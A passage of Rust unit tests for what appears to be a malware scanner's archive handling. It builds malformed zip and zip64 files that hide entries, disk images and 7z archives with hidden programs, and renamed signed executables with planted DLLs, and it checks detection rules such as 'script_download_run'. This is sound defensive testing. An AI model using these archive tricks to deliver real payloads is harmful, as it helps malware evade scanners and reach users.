        let pack = Pack::parse(br#"{"format":1,"version":1,"published":"x","rules":[{"id":"T","family":"T","severity":"malware","message_vi":"m","when":{"vba_module_name_any":["Module1","ThisWorkbook","Kangatang","Sheet1"]}}]}"#).unwrap();
        let worm = vba_project_bin();
        let sure = |name: &str, b: &[u8]| {
            let r = scan_named(name, b, Some(&pack), None);
            (r.verdict, r.sure(), r.should_quarantine())
        };
        assert_eq!(sure("a.xls", &worm), (Some(Severity::Malware), true, true));
        let files: &[(&str, &[u8])] = &[("2025/a.xls", &worm), ("2025/so sach.txt", b"data")];
        let packed: Vec<(&str, &[u8], bool)> = files.iter().map(|&(n, d)| (n, d, false)).collect();
        for (name, b) in [("sao luu.zip", zip_of(files)), ("sao luu.7z", seven(&packed)), ("sao luu.tgz", t::gzip(&t::build(files)))] {
            assert_eq!(sure(name, &b), (Some(Severity::Malware), true, false), "{name}");
        }
        assert!(!sure("luong.zip", &zip_of(&files[..1])).2, "one workbook, which can be cleaned");
        // Windows Defender's word, or a YARA match on bytes stored as they are, is no different.
        let mut r = scan_named("sao luu.tar", &t::build(files), None, None);
        let said = |rule: &str| Finding { severity: Severity::Malware, auto_quarantine: true, ..finding(rule.into(), "x".into(), "x".into()) };
        r.findings = vec![said("defender.Trojan_X"), said("yara.X")];
        assert!(r.sure() && !r.should_quarantine());
        r.findings.push(said("hash.trusted-1"));
        assert!(r.should_quarantine(), "the archive itself is known");
    }

    #[test]
    fn a_padded_program_in_a_zip() {
        let mut b = b"MZ".to_vec();
        b.resize(PACKED_CAP + 1, 0);
        assert_eq!(found("a.zip", &zip_of(&[("xem.exe", &b)])), ["builtin.program_padded@zip"]);
    }

    #[test]
    fn a_directory_that_says_less_than_it_holds() {
        // The end record counts one file; the directory lists two, and other tools unpack both.
        let mut z = zip_of(&[("a.txt", b"hello"), ("b.js", DROPPER)]);
        let end = memchr::memmem::rfind(&z, b"PK\x05\x06").unwrap();
        z[end + 8] = 1;
        z[end + 10] = 1;
        assert_eq!(found("a.zip", &z), ["builtin.zip_unreadable_program"]);
        z[end + 8] = 0;
        z[end + 10] = 0;
        assert_eq!(found("a.zip", &z), ["builtin.zip_unreadable_program"]);
        // The same through zip64's own end record, honest and not.
        let zip64 = |count: u64| {
            let mut z = zip_of(&[("a.txt", b"hello"), ("b.js", DROPPER)]);
            let end = memchr::memmem::rfind(&z, b"PK\x05\x06").unwrap();
            let tail = z.split_off(end);
            let mut rec = b"PK\x06\x06".to_vec();
            rec.extend(44u64.to_le_bytes());
            rec.extend([45, 0, 45, 0]);
            rec.extend([0u8; 8]);
            rec.extend(count.to_le_bytes());
            rec.extend(count.to_le_bytes());
            rec.extend(u64::from(u32::from_le_bytes(tail[12..16].try_into().unwrap())).to_le_bytes());
            rec.extend(u64::from(u32::from_le_bytes(tail[16..20].try_into().unwrap())).to_le_bytes());
            z.extend(rec);
            z.extend(b"PK\x06\x07\0\0\0\0");
            z.extend((end as u64).to_le_bytes());
            z.extend(1u32.to_le_bytes());
            z.extend(b"PK\x05\x06\0\0\0\0\xff\xff\xff\xff");
            z.extend([0xff; 8]);
            z.extend([0, 0]);
            z
        };
        assert_eq!(found("a.zip", &zip64(2)), ["builtin.script_download_run@zip"]);
        assert_eq!(found("a.zip", &zip64(1)), ["builtin.zip_unreadable_program"]);
        // Thousands of records that each claim a long name over the same bytes.
        let mut fake = b"PK\x03\x04".to_vec();
        for _ in 0..19_000 {
            let mut r = b"PK\x01\x02".to_vec();
            r.resize(46, b'a');
            r[28..30].copy_from_slice(&u16::MAX.to_le_bytes());
            fake.extend(r);
        }
        assert!(extract::zip_names_anyway(&fake).iter().map(String::len).sum::<usize>() < 64 << 20);
        found("a.zip", &fake);
    }

    #[test]
    fn source_code_named_after_paperwork() {
        let code = b"export function pay(invoice) { return invoice.total; }";
        assert!(found("app.zip", &zip_of(&[("src/payment.js", code), ("src/invoice.js", code)])).is_empty());
    }

    #[test]
    fn many_tiny_archives_stop_at_the_entry_budget() {
        let names: Vec<String> = (0..1500).map(|i| format!("{i}.txt")).collect();
        let small = zip_of(&names.iter().map(|n| (n.as_str(), &b""[..])).collect::<Vec<_>>());
        let many: Vec<(String, &[u8])> = (0..300).map(|i| (format!("{i}.zip"), &small[..])).collect();
        let big = zip_of(&many.iter().map(|(n, d)| (n.as_str(), *d)).collect::<Vec<_>>());
        // 450,000 entries claimed, 20,000 looked at.
        assert!(found("o.zip", &big).is_empty());
    }

    #[test]
    fn archives_with_more_files_than_are_looked_at() {
        let names: Vec<String> = (0..MAX_ENTRIES + 50).map(|i| format!("{i}.txt")).collect();
        let mut files: Vec<(&str, &[u8], bool)> = names.iter().map(|n| (n.as_str(), &b"x"[..], false)).collect();
        files.insert(5, ("Hoa don.js", DROPPER, false));
        assert_eq!(found("nhieu.7z", &seven(&files)), ["builtin.script_download_run@7z"]);
        let plain: Vec<(&str, &[u8])> = files.iter().map(|&(n, d, _)| (n, d)).collect();
        assert_eq!(found("nhieu.zip", &zip_of(&plain)), ["builtin.script_download_run@zip"]);
        assert_eq!(found("nhieu.tar", &t::build(&plain)), ["builtin.script_download_run@tar"]);
        let cab = cabinet::tests::build(&plain, cab::CompressionType::MsZip);
        assert_eq!(found("nhieu.cab", &cab), ["builtin.script_download_run@cab"]);
    }

    #[test]
    fn seven_zip_cabinet_and_tar_entries_are_scanned() {
        let cab = cabinet::tests::build(&[("Hoa don.js", DROPPER)], cab::CompressionType::MsZip);
        assert_eq!(found("hoa-don.7z", &seven(&[("Hoa don.js", DROPPER, false)])), ["builtin.script_download_run@7z"]);
        assert_eq!(found("hoa-don.cab", &cab), ["builtin.script_download_run@cab"]);
        assert_eq!(found("hoa-don.tar", &t::build(&[("Hoa don.js", DROPPER)])), ["builtin.script_download_run@tar"]);
        assert_eq!(found("Hoa don.js.gz", &t::gzip(DROPPER)), ["builtin.script_download_run@gz"]);
        // Ordinary files stay ordinary.
        assert!(found("anh.7z", &seven(&[("anh.jpg", b"\xff\xd8", false), ("setup.exe", b"MZ", false)])).is_empty());
    }

    #[test]
    fn hidden_payloads_beside_something_to_click() {
        let big = vec![0u8; 70_000];
        // A disk image: a program in sight, data hidden.
        assert_eq!(found("a.iso", &image(&[("PHOTOS.EXE", b"MZ", false), ("CONFIG.TMP", &big, true)], &[])), ["builtin.archive_hidden_program@iso"]);
        assert!(found("a.iso", &image(&[("SETUP.EXE", b"MZ", false), ("AUTORUN.INF", b"x", true), ("DISK.ICO", &big, true)], &[])).is_empty());
        // In a 7z only hidden programs and libraries count: Thumbs.db and the like are everywhere.
        assert_eq!(found("a.7z", &seven(&[("xem.exe", b"MZ", false), ("core.dll", b"MZ", true)])), ["builtin.archive_hidden_program@7z"]);
        assert!(found("a.7z", &seven(&[("xem.exe", b"MZ", false), ("Thumbs.db", &big, true)])).is_empty());
        let img = image(&[("ZOOM.LNK", b"x", false)], &[]);
        assert_eq!(found("a.iso", &img), ["builtin.archive_lone_script@iso"]);
        assert_eq!(found("a.zip", &zip_of(&[("Zoom.txt", b"x"), ("System Volume Information/helper.exe", b"MZ")])), ["builtin.archive_system_folder@zip"]);
    }

    #[test]
    fn a_signed_program_with_a_planted_library() {
        use crate::pe::tests::{build, sign, version, with_resources};
        let code = || vec![(".text", 0x6000_0020u32, vec![0x90u8; 4096])];
        let app = |original: &str, loads: &str| sign(&with_resources(&code(), &[(loads, &["f"])], &[(16, &version(&[("OriginalFilename", original)]))]));
        let lib = build(&code(), &[], true);
        let zip = |exe: &str, original: &str, dll: &str, lib: &[u8]| found("a.zip", &zip_of(&[(exe, &app(original, dll)), (dll, lib)]));
        let planted = ["builtin.archive_planted_library@zip"];
        // A player renamed to something tempting, and a library posing as Windows' own.
        assert_eq!(zip("Claude Pro.exe", "vlc.exe", "libvlc.dll", &lib), planted);
        assert_eq!(zip("viewer.exe", "viewer.exe", "Cabinet.dll", &lib), planted);
        // The program under its own name, an engine's default name, a signed library.
        assert!(zip("vlc.exe", "vlc.exe", "libvlc.dll", &lib).is_empty());
        assert!(zip("Slack.exe", "electron.exe", "ffmpeg.dll", &lib).is_empty());
        assert!(zip("Claude Pro.exe", "vlc.exe", "libvlc.dll", &sign(&lib)).is_empty());
        assert!(!renamed("7z2409-x64.exe", Some("7z.exe")) && !renamed("a.exe", None));
    }

    #[test]
    fn a_password_protected_zip_holding_a_program_is_suspicious() {
        // A zip whose entry has the "encrypted" flag set in both headers, as a password zip has.
        let mut z = zip_of(&[("setup.exe", b"MZ....")]);
        for sig in [&b"PK\x03\x04"[..], &b"PK\x01\x02"[..]] {
            let at = memchr::memmem::find(&z, sig).unwrap() + if sig[2] == 3 { 6 } else { 8 };
            z[at] |= 1;
        }
        assert_eq!(rules(&scan_named("tai-lieu.zip", &z, None, None)), ["builtin.zip_locked_program"]);
    }

    #[test]
    fn office_files_are_not_opened_as_archives_and_clean_zips_stay_clean() {
        let docm = zip_of(&[("[Content_Types].xml", b"<Types/>"), ("word/vbaProject.bin", &vba_project_bin())]);
        let r = scan_named("bao-cao.docm", &docm, None, None);
        assert!(!rules(&r).iter().any(|x| x.ends_with("@zip")), "{:?}", rules(&r));
        let z = zip_of(&[("Bao cao.docx", b"PK not really"), ("anh.jpg", b"\xff\xd8"), ("setup.exe", b"MZ")]);
        assert!(rules(&scan_named("tai-lieu.zip", &z, None, None)).is_empty());
    }
}
